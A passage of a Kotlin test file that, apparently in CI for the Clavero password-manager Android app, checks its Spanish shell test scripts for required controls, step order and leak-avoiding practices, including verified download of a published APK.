            "[ \"\$(tail -n 1 \"\$resultado\")\" = FIN ] || falla", "        *) falla \"El resultado tiene una línea que no se espera.\" ;;\n",
            "    \"VEREDICTO \$que: MAL. \"*) falla ", "        *) falla \"No hay veredicto de «\$que».\" ;;\n",
            // B-4 of its review: a list that could not be read does not say that nothing is left; I-4: a green nobody expected is said.
            "canario\\.hprof", "' <<< \"\$listado\" || falla", "echo \"::warning::El canario da BIEN en «\$que»", "[ -z \"\$restos\" ] || falla",
            // R79: every time asked for is done, and any in red is red. The library says that it keeps no buffers.
            "grep -qxF \"Reservas de kotlinx.serialization: ninguna.\" \"\$resultado\" || falla", "\nfor ((n = 1; n <= pasadas; n++)); do\n",
            "    set +e\n    (set -e; una)\n    acaba=\$?\n    set -e\n", "if [ \"\$acaba\" != 0 ]; then rojas+=\" \$n\"; continue; fi\n", "|| falla \"Falta el volcado de Java, \$cual.\"",
            "for cual in \"tras abrir y bloquear sin más\" \"con la bóveda bloqueada\"; do\n", "echo \"::warning::El canario da MAL en «java»: con las reservas a 0 no se esperaba, vuelve al director (R79).\"",
            "\n[ -z \"\$rojas\" ] || falla",
            // CI #218: a walk that does not end says which window is in front and whether the screen is another one, before the app is uninstalled.
            "then quien=\"\$(quien_esta)\"; fi\n", "falla \"El recorrido no acaba: \${linea#ERROR } (\$quien)\"", "falla \"El recorrido no acaba en \${CANARIO_TOPE:-1200} s (\$(quien_esta)).\"",
        )
        // Task S: the probe ends with a failure if a control sees what must not be there yet or if any of the seven has no answer.
        needs(
            "sonda-google.sh", "comprobar_apk", "py autoprueba", "falla \"Control: ",
            "\n        [ \"\$antes\" = 0 ] || control_roto+=\"S3, ",
            "\n    if [ \"\$(nodos_de \"\$selector\")\" != 0 ]; then\n        control_roto+=\"S7, ",
            // M-4 of its review: Clavero that never reaches its first screen is a failure, not only four «no».
            "[ -z \"\$sin_primera\" ] || falla",
            "[ -z \"\$control_roto\" ] || falla", "[ -z \"\$faltan\" ] || falla",
        )
        // The plain ways of printing what the screen or a dumpsys says. It is no proof that nothing leaks: the review reads the rest.
        for (name in listOf("sonda-google.sh", "campo.sh", "campo-contrato.sh", "campo-gboard.sh", "campo-memoria.sh", "campo-pantalla.sh")) {
            for (bad in listOf("cat \"\$trabajo", "di \"\$(cat", "pull ")) if (bad in code.getValue(name)) problems += "$name uses $bad"
        }
        // Task 0b.6: its controls before any sequence, the 16 of them three times in the two fields, and any failure ends it in red.
        needs(
            "campo-contrato.sh", "\ncomienza \"\$apk\"\n", "|| falla \"Control: el campo de hoy no deja leer", "|| falla \"Control: con una unidad cambiada",
            "falla \"Control: «De hoy sin marca»", "for vez in 1 2 3; do\n    for campo in \"De hoy\" \"Propio\"; do", "\ncuenta_fallos \"El contrato no se cumple\"\n",
        )
        needs(
            "campo.sh", "comprobar_apk \"\$1\"", "py autoprueba", "[ \"\${#orden_de_fallos[@]}\" -gt 0 ] || return 0", "\n    falla \"\$1: fallos distintos",
            // Only what the test app may answer reaches the log.
            "\n    autoprueba_de_dato\n", "\n    autoprueba_de_lo_comun\n", "[ -z \"\$(dato \"\$trabajo/teclado.txt\")\" ] || falla", "no recibía lo que se escribe hasta tocar otro campo",
        )
        // R37-2 and R37-3: the counters around each step, where the focus is said before the field is touched again, and row 18 alone
        // only after the controls. A counter that sees nothing proves nothing.
        needs(
            "campo-contrato.sh", "        antes=\"\$cuentas\" bien=1\n        paso \"\$orden\" \"\$hex\" \"\$n\" || bien=\"\"\n        lee_cuentas\n",
            "\" -le 300 ]]; then falla ", "[ -z \"\$veces\" ] || falla \"Control: los contadores", "\necho \"Controles: bien.\"\n",
            "\nif [ -n \"\$veces\" ]; then solo_la_18; fi\n", "\n    cuenta_fallos \"La fila 18 no se cumple\"\n",
        )
        needs("campo.sh", "DE_CONTADORES=\"[0-9]{1,9}( [0-9]{1,9}){\$((\${#CONTADORES[@]} - 1))}\"", "    espera_campo \"\$1\" || bien=1\n", "    return \"\$bien\"\n")
        // R37-4: who took the focus away and how tall things are, before anything is touched; only figures of the keyboard's window;
        // R39-4 and R39-6: the two windows, the one of before first half of its times; the control that has to fail; the edges judged by the
        // counters of the cause; in every window, a loss that is told (B11); the state said before any cure, and the cures in their order; and no end by a deaf field nor by the time.
        needs(
            "campo-contrato.sh", "\n        if pierde_alguno; then di_perdida \"\$nombre, \$cual_paso\"; fi\n",
            "\n        33) con_antigua=3 con_dialogo=6 ;;\n        36) con_antigua=\"\" con_dialogo=3 de_veces=\$(((veces + 1) / 2)) ;;\n        *) falla ",
            "if [ \$((vez / con_antigua % 2)) = 1 ]; then casos=(antigua borde); else casos=(borde antigua); fi\n", "if [ \$((vez % con_dialogo)) = 0 ]; then casos+=(dialogo); fi\n",
            "if [ -n \"\$callada\" ]; then juzga \"\$nombre\" \"se pierde lo escrito y el teclado dice que está hecho\"; fi\n",
            "if [ -n \"\$sigue_ahi\" ]; then juzga \"\$nombre\" \"pierde el foco y nada lo dice: el teclado sigue ahí\"\n",
            "    elif [ -n \"\$la_fila_falla\" ]; then juzga \"\$nombre\" \"la fila falla sin perder el foco\"; fi\n",
            "[[ \"\$juicio\" == distinto:* ]] && [ -n \"\${PROPIOS[\$campo]:-}\" ]; then callada=1; fi\n",
            // The keyboard has to be in sight before the row, and out of it twice after a loss.
            "\n    asoma_el_teclado \"\$campo\" || return 1\n    lee_cuentas\n", "    until pide asoma - \"\${PROPIOS[\$1]}\" && [ \"\$dicho\" = 1 ]; do\n",
            "if pide asoma - \"\${PROPIOS[\$1]}\" && [ \"\$dicho\" = 0 ]; then sin_verlo=\$((sin_verlo + 1)); else sin_verlo=0; fi\n        if [ \"\$sin_verlo\" -ge 2 ]; then break; fi\n",
            "then sigue_ahi=1; break; fi\n        sleep 0.5\n",
            // Where a failure is judged: from edge to edge all of them, and in every window the end and the first tap.
            "\n    if [ \"\$caso\" = borde ]; then se_apunta=\"\"; fi\n", "\n    se_apunta=\"\" variante=\"\"\n    casos=(antigua borde dialogo)\n",
            "\"llegan a la vista\"* | \"tiene el foco\"*) juzga ", "\n        if primer_toque \"\$campo\"; then\n",
            "sordos[\$caso]=\$((sordos[\$caso] + 1)); juzga \"\$nombre\" \"tras perder el foco no vuelve con un toque\"",
            "\njuzga() { local se_apunta=\"\"; fallo \"\$@\"; }\n",
            "\ntras_los_controles() { [ \$(((vez - 1) / 2 % 2)) = 0 ]; }\n", "minimo=\$(((toca[antigua] + 9) / 10))\n",
            "if [ \"\$la_pantalla\" != 0 ]; then por_la_causa[\$caso]=", "[ \"\${por_la_causa[antigua]}\" -ge \"\$minimo\" ] || fallo \"El control\"", "[ \"\${hechas[\$caso]}\" = \"\${toca[\$caso]}\" ] || fallo \"La pasada\"",
            "    di_estado \"\$1\"\n    pantalla_dice vacia || true\n    for cura in \"un toque y nada más\" \"otro proceso del teclado de prueba\" \"abrir otra vez la pantalla\"; do\n",
            "[ \"\$SECONDS\" -lt \"\$TOPE_DE_LA_TANDA\" ] || ",
        )
        needs("campo.sh", "        grep -oE '(mGivenContentInsets|mGivenVisibleInsets)=", "DEL_RASTRO=\"\$METODO( \$METODO){0,19}|sin rastro\"\n")
        if (Regex("al_fallar \"[^\n]*\\n +retoma ").findAll(code.getValue("campo-contrato.sh")).count() != 2) problems += "campo-contrato.sh touches the field before saying where the focus is"
        val contrato = code.getValue("campo-contrato.sh")
        if (contrato.indexOf("\necho \"Controles: bien.\"") !in 0 until contrato.indexOf("then solo_la_18; fi")) problems += "campo-contrato.sh repeats row 18 without its controls first"
        if (contrato.indexOf("Controles: bien.") !in 0 until contrato.indexOf("for vez in 1 2 3; do")) problems += "campo-contrato.sh runs without its controls first"
        problems += updateScripts(code.getValue("apk-2.1.2.sh"), code.getValue("subida.sh"))
        // CI #183: a keyboard just installed is waited for, and Android's own setting says it is in use, not the exit code of `ime`.
        needs("comun.sh", "if [ \"\$(teclado_en_uso)\" = \"\$puesto\" ]; then return 0; fi", "[ \$((SECONDS - inicio)) -lt \"\$tope\" ] || break", "«ime» responde: ")
        needs("campo.sh", "pon_teclado \"\$paquete\" \"\$ESPERA_TECLADO\" || falla ")
        for ((name, s) in code) if (name != "comun.sh" && "ime enable" in s) problems += "$name enables a keyboard by itself, without waiting for it"
        // Task 0b.7: what is measured with keys and with Gboard, three times, each with its control, and red if anything fails.
        needs(
            "campo-gboard.sh", "\ncomienza \"\$apk\"\n", "|| falla \"Control: ninguna orden de copiar", "su control no escribe con la conexión todavía en uso", "\ncuenta_fallos \"El campo no se porta como se espera\"\n",
            "[ \"\$opciones_del_menu\" = \"Pegar, Vaciar\" ] || fallo", "[ \"\$dicho\" = prueba ] || fallo",
            // R16-15 goes back to the director: it is said even if everything else is right.
            "**VUELVE AL DIRECTOR (R16-15):**", "echo \"::warning::VUELVE AL DIRECTOR (R16-15): ",
        )
        val gboard = code.getValue("campo-gboard.sh")
        if (Regex("for vez in 1 2 3; do").findAll(gboard).count() != 2) problems += "campo-gboard.sh does not repeat the keys and Gboard three times"
        if (gboard.indexOf("\n    control_b4\n") !in 0 until gboard.indexOf("for vez in 1 2 3; do")) problems += "campo-gboard.sh runs without its control first"
        // Task 0b.8: accessibility, focus, rotation and work, three times; what sees nothing says so by its control; and no crash on
        // Android's own record, in the three scripts of the field.
        needs(
            "campo-pantalla.sh", "\ncomienza \"\$apk\"\n", "for vez in 1 2 3; do\n    b8_nodo\n    b9_dialogo_y_b8_eventos\n    vuelve\n    vacia_componiendo\n    giro\n",
            "\ncon_talkback\n", "fallo \"B8, el control de los eventos\"", "[ \"\$malos\" -eq 0 ] || fallo", "[ \"\${BASH_REMATCH[2]}\" -le 16000 ] || fallo",
            "espera_que accesibilidad apagada", "pm grant",
            // CI #209: only Android 13's dump may say no name, and the view always has to say it, and that it is this one.
            "    [ \"\$dicho\" = \"\$5\" ] || fallo \"\$1\" \"la vista da: ", "    pide foco || true\n    [ \"\$dicho\" = \"\${PROPIOS[\$2]}\" ] || fallo \"\$1\" ",
            "\nen_el_volcado=\"con su nombre\"\nif [ \"\$(adb_ shell getprop ro.build.version.sdk | tr -d '\\r')\" = 33 ]; then en_el_volcado=\"el volcado no dice nombres\"; fi\n",
            "suyo=\"password, focusable, \$en_el_volcado\" acciones=\"clave editable enfocable nombre pegar poner\"\n",
            "\ncuenta_fallos \"El campo no convive como se espera\"\n",
        )
        needs("campo.sh", "if [ \"\$todos\" -eq 0 ]; then fallo ", "elif [ \"\$malos\" -gt 0 ]; then fallo ", "py cierres ")
        // CI #197: a screen that could not be read is not one without the app, and it says why in words of its own.
        needs(
            "comun.sh", "        if py volcado \"\$trabajo/ui.xml\" > /dev/null 2>&1; then return 0; fi\n    fi\n    rm -f \"\$trabajo/ui.xml\"\n    sin_pantalla=",
            "que=\"\$(grep -oE '[A-Za-z]+(Exception|Error)\\b'",
        )
        needs("campo.sh", "if [ \"\$leidas\" = 0 ]; then motivo=\"la pantalla no se ha podido leer ninguna")
        for ((name, s) in code) if (name != "comun.sh" && "uiautomator dump " in s.replace("«uiautomator dump --windows»", "")) problems += "$name reads the screen by itself"
        // CI #190: the one that listens to the events is ended by the name it gives itself, or no screen can be read for a minute.
        needs("comun.sh", "'pkill -f \"^uiautomator\"'")
        for ((name, s) in code) if (name != "comun.sh" && "pkill" in s) problems += "$name ends what it left running by itself"
        // The review of task 0b.8: one field at a time (S-1), orders that arrive (S-2) and one that was on its way (S-4).
        needs(
            "campo-pantalla.sh", "\n    if oye \"Propio del diálogo\" borra; then\n", "\n        if oye \"De Android\"; then\n",
            "llega ordena \$n || { fallo", "exige \"\$que, lo que viene de camino\" \"Propio\" bien= ",
        )
        // Task 0b.9 (B6): each measure in a new process, its two controls, and no dump kept nor printed.
        needs(
            "campo-memoria.sh", "\ncomienza \"\$apk\"\n", "for vez in 1 2 3; do\n    mide_memoria \"De hoy\" \"letra a letra\"\n    mide_memoria \"Propio\" \"letra a letra\"\n",
            "\n    estrena\n", "|| falla \"La app de prueba no se cierra", "[ \"\$trozo\" -lt 8 ] || fallo", "[ \"\$veces\" -ge 1 ] || fallo \"B6, el control: ",
            "else pide basura && ", "**El control de la basura no sale siempre", "\n    rm -f \"\$volcado\"\n    adb_ shell rm -f \"\$en_el_emulador\"", "\ncuenta_fallos \"B6 no se cumple\"\n",
        )
        // Its review: garbage from before the first letter (U-1), the loose letters said (U-2) and what was typed, looked at only
        // after the dumps of a full field (U-5).
        needs(
            "campo-memoria.sh", "return 1; }\n    ya_hay_basura=1\n", "ni las letras sueltas, que el teclado entrega una a una", "[ \"\$trozo\" -ge 4 ] && [ \"\$trozo\" -le 7 ]",
            "py trozo \"\$volcado\" \"\$sin_escribir\"", "\n    [ \"\${a_mirar[\$una]}\" -gt \"\$mayor_azar\" ] || continue\n",
            "\n        done\n        if [ \"\$momento\" = escrito ] && [ \"\$campo\" = Propio ]; then\n            mide \"\$campo\" \"bien=\$patron\"\n            [ \"\$cual\" = bien ] || sin_medir ",
        )
        // U-4: only what is new in the history counts, a plain field is the control, and the dump goes to no file.
        needs(
            "campo-pantalla.sh", "\n    autorrelleno\n", "[ \"\$nuevas\" = 0 ] || fallo", "nuevas_sesiones \"De control\" ControlActivity ||", "nuevas_sesiones \"Propio\" PruebaCampoActivity ||",
            "el control no sale: no prueba nada", "[ \"\$dicho\" = hecho ] || fallo \"\$que\" \"«\${n%% *}» da", "ids_de_autorrelleno() { adb_ shell dumpsys autofill 2> /dev/null | py autorrelleno \"\$1\"; }",
        )
        val sesiones = code.getValue("campo-pantalla.sh").substringAfter("\nnuevas_sesiones() {", "").substringBefore("\nmotivo=")
        if (Regex("nuevas_sesiones \"([^\"]*)\"").findAll(sesiones).map { it.groupValues[1] }.toList() != listOf("De control", "Propio")) problems += "campo-pantalla.sh, the fields of the measure of autofill"
        if (code.values.sumOf { Regex("dumpsys autofill|vuelca autofill").findAll(it).count() } != 1) problems += "the history of autofill is read somewhere else"
        val memoria = code.getValue("campo-memoria.sh")
        if (Regex("(?m)^\\s*mide ").findAll(memoria).count() != 1) problems += "campo-memoria.sh asks for the text of the fields more than once"
        for (bad in listOf("pantalla_dice", "hay_texto", "mira ", "exige ", "listo ")) {
            if (bad in memoria) problems += "campo-memoria.sh asks for the text of the fields: $bad"
        }
        needs("emulador.py", "LETRAS[(i * 7 + 3) % len(LETRAS)]", "return pos == len(d) and etiqueta == 0x2C and objetos")
        for (name in listOf("campo-contrato.sh", "campo-gboard.sh", "campo-memoria.sh", "campo-pantalla.sh")) needs(name, "\nmira_cierres\n")
        needs("alineacion.sh", "\"\$zipalign\" -c -P 16 4 \"\$apk\"", "falla \"Control: zipalign acepta", "py elf")
        val control = code.getValue("fa0-08.sh")
        if (control.indexOf("instala \"\$sin\"") !in 0 until control.indexOf("instala \"\$apk\"")) problems += "fa0-08.sh runs without its control first"
        // Task P.2 (RB-4): still in the control, the screen without the core is seen with the light and the dark theme.
        if (control.indexOf(bothThemes) !in control.indexOf("instala \"\$sin\"") until control.indexOf("detectores_ven ")) problems += "fa0-08.sh does not show the screen without the core with both themes"
        if (control.indexOf("detectores_ven ") !in control.indexOf("instala \"\$sin\"") until control.indexOf("instala \"\$apk\"")) problems += "fa0-08.sh trusts detectors that have not seen a report"
        val fa10 = code.getValue("fa0-10.sh")
        if (Regex("""(?m)(^|[;&|]|\bif|\bthen)\s*toca """).findAll(fa10).count() != 1) problems += "fa0-10.sh taps without knowing if the tap arrives"
        // R65-4: where the core is comes from the APK of that very run, and both counts use it.
        val place = "\nso=\"\$(py posicion \"\$apk\" x86_64)\"\n[[ \"\$so\" =~ ^[0-9a-f]+\$ ]] || falla "
        if (fa10.indexOf(place) !in 0 until fa10.indexOf("for checkjni in 0 1; do")) problems += "fa0-10.sh does not know where the core is"
        if (Regex("marcos_del_nucleo[^\n]*").findAll(fa10).map { it.value }.toList() != List(2) { "marcos_del_nucleo \"\$pid\" \"\$so\")\" || exit 1" }) problems += "fa0-10.sh counts frames that are not of the core"
        if (Regex("for n in 1 2 3; do").findAll(fa10).count() != 2) problems += "fa0-10.sh does not repeat the control and each mode three times"
        if (fa10.indexOf("\"\$control\"") !in 0 until fa10.indexOf("sin_informe ")) problems += "fa0-10.sh runs the guard without its control first"
        return problems
    }

    /**
     * M-1 of the review of task P.1: the lines that make each check binding, whole, with the failure at their end, and the
     * functions the rest trusts, whole too: with «falla» turned into «di», the text of the check would still be there.
     */
    private val bindingOfTheApk = """
        curl -q --fail --silent --show-error --location --proto '=https' --proto-redir '=https' --retry 3 --max-time 300 -o "§publicado" "§URL" \
        || falla "No se ha podido descargar el APK publicado de la 2.1.2."
        suma_bien "§publicado" || falla "El APK descargado no tiene la suma SHA-256 de la 2.1.2 publicada."
        certs="§("§(herramienta apksigner)" verify --print-certs "§1")" || falla "apksigner no da por buena la firma de §(basename "§1")."
        [[ "§huella" =~ ^[0-9A-F]{64}§ ]] || falla "§(basename "§1") no tiene un solo firmante."
        [ "§huella" = "§HUELLA_ANTIGUA_DE_SUBIDA" ] || falla "El APK publicado no está firmado con la clave de subida de entonces."
        grep -q "^package: name='io.github.egt17baa.seguridad' versionCode='143' versionName='2.1.2' " <<< "§ficha" || falla "El APK publicado no es Clavero 2.1.2 con versionCode 143."
        grep -Eq "^ *revision: \"§COMMIT\"\§" <<< "§control" || falla "El APK publicado no sale del commit de la v2.1.2."
        if suma_bien "§alterado"; then falla "Control: la suma acepta un APK con un byte cambiado."; fi
    """.trimIndent().replace("§", "${'$'}").lines()

    private val bindingOfTheUpdate = """
        trap borra EXIT
        comprobar_apk "§nuevo" "§nueva"
        falla "§CASO, paso «§PASO»: §1.§NOTA §donde"
        if [ "§modo" = cualquiera ] || [ "§DATO" = 1 ]; then return 0; fi; apagado=§((apagado + 1)) ;;
        aqui_falla "en §ESPERA s no se ha visto §que (§buenas lecturas sin él, §malas fallidas)"
        sale="§(sub copia "§copia" "§2" 2>&1)" || aqui_falla "§sale"
        sale="§(sub instalado "§trabajo/ficha.txt" "§paquete" 2>&1)" || aqui_falla "§sale"
        cmp -s "§original" "§vuelto" || aqui_falla "el adjunto guardado no es el que se añadió"
        cmp -s "§boveda_una" "§otra_vez" && cmp -s "§boveda_dos" "§copia" || aqui_falla "las bóvedas de la 2.1.2 han cambiado"
        [ "§VERSION" = 143 ] && [ "§PRIMERA" = "§PRIMERA_ANTIGUA" ] || aqui_falla "la 2.1.2 instalada ya no es la misma"
        adb_ uninstall "§antigua" > /dev/null 2>&1 || aqui_falla "Android no desinstala la 2.1.2"
        if esta "§antigua"; then aqui_falla "la 2.1.2 sigue instalada"; fi
        esta "§nueva" || aqui_falla "la 3.0 ya no está"
        if [ -n "§{3:-}" ] && [ "§(basename "§(dirname "§RUTA")")" != "§3" ]; then aqui_falla "la copia no está en la carpeta elegida"; fi
        [[ "§ruta" =~ ^/data/data/§nueva/files/vaults/[A-Za-z0-9_-]+/vault\.bin§ ]] || aqui_falla "la 3.0 no tiene una sola bóveda nueva"
        [ -z "§viejas" ] || aqui_falla "siguen ahí archivos «§nombre» de antes"
        [ -z "§de_antes" ] || aqui_falla "hay una copia de antes de la 3.0, y nada se ha actualizado en su sitio"
    """.trimIndent().replace("§", "${'$'}").lines()

    private val exactFunctions = mapOf(
        "mira" to """
            local sale r=0
            pantalla_sin_avisos || return 2
            sale="§(sub "§1" "§trabajo/ui.xml" "§{@:2}" 2> /dev/null)" || r=§?
            [ "§r" != 1 ] || return 1
            [ "§r" = 0 ] && [[ "§sale" =~ ^([0-9]+)\ ([0-9]+)\ ([0-9]+)§ ]] || return 2
            X="§{BASH_REMATCH[1]}" Y="§{BASH_REMATCH[2]}" DATO="§{BASH_REMATCH[3]}"
        """,
        "trae" to """
            local alli aqui
            alli="§(adb_ shell "sha256sum '§1'" 2> /dev/null | tr -d '\r')" || alli=""
            adb_ exec-out "cat '§1'" > "§2" 2> /dev/null || aqui_falla "no se ha podido leer un archivo del emulador"
            aqui="§(sha256sum < "§2")"
            [[ "§{alli%% *}" =~ ^[0-9a-f]{64}§ ]] && [ "§{alli%% *}" = "§{aqui%% *}" ] || aqui_falla "un archivo del emulador no ha llegado entero"
        """,
        "espera_ver" to """
            local modo="§1" inicio=§SECONDS r buenas=0 malas=0 apagado=0 que
            shift
            que="§(nombre_de "§@")"
            while :; do
                r=0
                mira "§@" || r=§?
                case "§r" in
                    0) if [ "§modo" = cualquiera ] || [ "§DATO" = 1 ]; then return 0; fi; apagado=§((apagado + 1)) ;;
                    1) buenas=§((buenas + 1)) ;;
                    *) malas=§((malas + 1)) ;;
                esac
                [ §((SECONDS - inicio)) -lt "§ESPERA" ] || break
                sleep 1
            done
            if [ §((buenas + apagado)) = 0 ]; then aqui_falla "se esperaba §que, pero en §ESPERA s no se ha podido leer la pantalla ni una vez (§malas intentos)"; fi
            if [ "§apagado" -gt 0 ]; then aqui_falla "§que está, pero no se ha visto activado en §ESPERA s (§apagado lecturas desactivado, §buenas sin él, §malas fallidas)"; fi
            aqui_falla "en §ESPERA s no se ha visto §que (§buenas lecturas sin él, §malas fallidas)"
        """,
        "pulsa" to """
            local de="§1" nombres inicio r
            IFS='|' read -r -a nombres <<< "§2"
            shift 2
            espera_ver activo nodo "§de" "§{nombres[@]}"
            toca_ahi
            inicio=§SECONDS
            while [ §((SECONDS - inicio)) -lt §((ESPERA / 3)) ]; do
                sleep 1
                if mira "§@"; then return 0; fi
            done
            r=0
            mira nodo "§de" "§{nombres[@]}" || r=§?
            if [ "§r" = 0 ] && [ "§DATO" = 1 ]; then toca_ahi; fi
            espera_ver cualquiera "§@"
        """,
        // Task 3.6: Android's notice that an app does not respond. Never waited for if it is of Clavero, and never without an end.
        "pantalla_sin_avisos" to """
            local xy de
            pantalla || return 1
            xy="§(sub aviso "§trabajo/ui.xml" 2> /dev/null)" || return 0
            de="§(adb_ shell dumpsys window windows 2> /dev/null | tr -d '\r' | sed -n 's/^.*Application Not Responding: \([A-Za-z0-9._:]*\).*§/\1/p' | sort -u | paste -sd ' ')" || de=""
            sin_pantalla="hay un aviso de que §{de:-una app que no se sabe} no responde"
            case "§de" in
                "") return 1 ;;
                *"§antigua"* | *"§nueva"*) aqui_falla "Clavero no responde, según Android" ;;
            esac
            AVISOS=§((AVISOS + 1))
            [ "§AVISOS" -le 5 ] || aqui_falla "Android ha avisado más de 5 veces de que otra app no responde; la última, §de"
            adb_ shell input tap §xy > /dev/null 2>&1 || aqui_falla "Android no admite un toque"
            di "§CASO, paso «§PASO»: Android avisa de que §de no responde; se toca «Wait» (§AVISOS de 5)."
            sleep 2
            return 1
        """,
    ).mapValues { (_, b) -> b.trimIndent().replace("§", "${'$'}").lines().joinToString("\n") { "    $it" } }

    /**
     * R28-3 and R28-5 of 3.0 (case D, in place of A, B and C of task P.1, which updated in place): the 2.1.2 is the one
     * published, checked before anything else reads it, downloaded with no credential and never signed again; 3.0 is installed
     * next to it, and the two vaults go from one to the other only by their copies, in the order of the README's steps. The
     * 2.1.2 is deleted once, at the end, and 3.0 is looked at again after that.
     */
    private fun updateScripts(apk: String, update: String): List<String> {
        val problems = mutableListOf<String>()
        fun body(s: String, name: String) = s.substringAfter("\n$name() {\n", "").substringBefore("\n}\n")
        val steps = listOf(
            "releases/download/v2.1.2/Clavero-v2.1.2.apk", "3ab35808454d3525c44506e1070a241080b5774408be4bed333b33942fe3dd4c", "suma_bien \"\$publicado\"",
            "HUELLA_ANTIGUA_DE_SUBIDA=\"$OLD_UPLOAD_CERT\"", "versionCode='143' versionName='2.1.2'", "9a994b07262e31f128fe89b81099019e16964451",
        )
        for (s in steps) if (s !in apk) problems += "apk-2.1.2.sh without: $s"
        if ("sha256sum --check --status" !in body(apk, "suma_bien")) problems += "apk-2.1.2.sh does not check the sum"
        val order = listOf("suma_bien \"\$publicado\"", "certificado \"\$publicado\"", "aapt2)\" dump badging \"\$publicado\"", "version-control-info").map { apk.indexOf(it) }
        if (order.any { it < 0 } || order != order.sorted()) problems += "apk-2.1.2.sh checks in another order: $order"
        if (Regex("falla \"Control: ").findAll(apk).count() != 2) problems += "apk-2.1.2.sh without its control"
        if ("apksigner)\" sign" in apk) problems += "apk-2.1.2.sh signs the 2.1.2 again"
        for (bad in listOf("Authorization", "TOKEN", "--user", "--netrc", "--insecure", " -k ", "gh api")) if (bad in apk) problems += "apk-2.1.2.sh uses $bad"

        for ((name, script, binding) in listOf(Triple("apk-2.1.2.sh", apk, bindingOfTheApk), Triple("subida.sh", update, bindingOfTheUpdate))) {
            val lines = script.lines().map { it.trim() }
            for (b in binding) if (b !in lines && lines.none { it == "0) $b" || it == "1) $b" }) problems += "$name without the whole line: $b"
            if (Regex("""\bexit\s+0\b|\bexit\s*(;|$)""", RegexOption.MULTILINE).containsMatchIn(script)) problems += "$name can end well before its end"
            val twice = Regex("""(?m)^\s*(\w+)\(\) \{""").findAll(script).map { it.groupValues[1] }.groupingBy { it }.eachCount().filter { it.value > 1 }.keys
            if (twice.isNotEmpty()) problems += "$name defines twice: $twice"
        }
        for ((name, b) in exactFunctions) if (body(update, name) != b) problems += "subida.sh: $name is not the reviewed one"
        fun inOrder(name: String, vararg steps: String) {
            var from = 0
            for (s in steps) {
                val at = ("\n" + body(update, name) + "\n").indexOf("\n    $s", from)
                if (at < 0) problems += "subida.sh, $name without, in its order: $s" else from = at + 1
            }
        }
        inOrder(
            "caso_d", "desde_cero\n", "elige_maestra \"\$MAESTRA\"", "crea_entrada \"Nota\" \"\$UNA\" \"Nota\" \"\$TEXTO\"", "adjunta\n", "exporta \"\$COPIA_UNA\"",
            "crea_otra \"\$SEGUNDA\" \"\$OTRA_MAESTRA\"", "crea_entrada \"Acceso\" \"\$DOS\" \"Contraseña\" \"\$CLAVE\"", "exporta \"\$COPIA_DOS\"",
            "lee_bovedas \"\$boveda_una\" \"\$boveda_dos\"", "copia_igual \"\$COPIA_UNA\" \"\$boveda_una\"", "copia_igual \"\$COPIA_DOS\" \"\$boveda_dos\"",
            "instala_al_lado\n", "importa \"\$importar\" \"\$COPIA_UNA\" \"\$MAESTRA\"", "importa \"\$importar_nueva\" \"\$COPIA_DOS\" \"\$OTRA_MAESTRA\"", "comprueba_las_dos dos ",
            "sigue_la_antigua\n", "lee_bovedas \"\$otra_vez\" \"\$copia\"", "cmp -s ", "en \"\$antigua\"", "comprueba_las_dos dos ",
            "desinstala_la_antigua\n", "en \"\$nueva\"", "comprueba_las_dos una ", "comprueba_una_copia\n", "la_30_por_su_cuenta",
        )
        // R42-1: the kept copy, one entry of each kind, the texts as the app writes them, and nothing is imported.
        val informe = listOf(backupCheckVersion(3), backupCheckEntries(4)) + listOf(EntryType.LOGIN, EntryType.SEED, EntryType.NOTE, EntryType.TOTP).map { backupCheckType(it, 1) } + backupCheckAttachments(1, 1)
        inOrder(
            "comprueba_una_copia", "adb_ push \"\$raiz/app/src/test/resources/seguridad/\$GUARDADA\"", "elige_archivo \"\$GUARDADA\"", "escribe \"\$su_maestra\" \"\$GUARDADA_MAESTRA\"",
            "pulsa \"\$paquete\" \"\$hazlo\" nodo \"\$paquete\" \"\$sin_problemas\"", "for linea in ${informe.joinToString(" ") { "\"$it\"" }}; do\n        baja_hasta nodo \"\$paquete\" \"\$linea\"\n    done\n",
        )
        if ("importa " in body(update, "comprueba_una_copia") || "\nGUARDADA=\"backup-2.1.2.sgbak\"\n" !in update) problems += "subida.sh checks another copy, or imports it"
        // B-4 of the review of the block: what the cases of task P.1 saw of 3.0 in the release APK, now at the end of this one.
        inOrder("escribe_una_vez", "con_foco \"\$1\" || aqui_falla ", "adb_ shell input text \"\$2\"")
        inOrder(
            "elige_maestra", "    escribe \"\$una\" \"\$1\"", "    escribe \"Repítela\" \"\$1\"", "    if ! maestras_distintas; then break; fi", "    [ \"\$vez\" != 3 ] || aqui_falla ",
            "cierra_teclado\n", "if maestras_distintas; then aqui_falla ", "pulsa \"\$paquete\" \"\$2\"",
        )
        inOrder("crea_otra", "abre_bovedas\n", "pulsa \"\$paquete\" \"\$boveda_nueva\"", "escribe \"\$nombre_boveda\" \"\$1\"", "elige_maestra \"\$2\" \"\$crear\"")
        inOrder(
            "la_30_por_su_cuenta", "apunta_bovedas\n", "crea_otra \"\$TERCERA\" \"\$TERCERA_MAESTRA\"", "crea_entrada \"Nota\" \"\$TRES\" \"Nota\" \"\$TEXTO_TRES\"",
            "exporta \"\$COPIA_TRES\"", "lee_la_nueva \"\$boveda_tres\"", "copia_igual \"\$COPIA_TRES\" \"\$boveda_tres\"", "abre\n", "abre_tres\n", "mira_tres\n",
            "importa \"\$importar_nueva\" \"\$COPIA_TRES\" \"\$TERCERA_MAESTRA\"", "mira_tres\n", "elige_carpeta\n", "lee_la_nueva \"\$boveda_tres\"",
            "copia_igual \"\$automatica*.sgbak\" \"\$boveda_tres\" \"\$CARPETA\"", "abre\n", "abre_tres\n", "mira_tres\n", "de_antes=",
        )
        inOrder("mira_tres", "espera_ver cualquiera empieza \"\$paquete\" \"\$TERCERA\"", "mira_dentro \"\$TRES\" \"\$TEXTO_TRES\"")
        inOrder("elige_carpeta", "pulsa \"\$selector\" \"\$(IFS='|'; echo \"\${usar_carpeta[*]}\")\"", "espera_ver cualquiera nombra \"\$selector\" \"\$CARPETA\"", "espera_archivo \"\$automatica*.sgbak\"")
        // B-3: nothing of a run before is taken for something of this one.
        inOrder("desde_cero", "for nombre in \"*.sgbak\" \"Vuelto-*.txt\"; do\n", "    viejas=", "    [ -z \"\$viejas\" ] || aqui_falla ", "pon \"\$publicado\"")
        // I-1 and I-2 of the review of P.1: a new process reads what was written, and the content is looked at, not only the name.
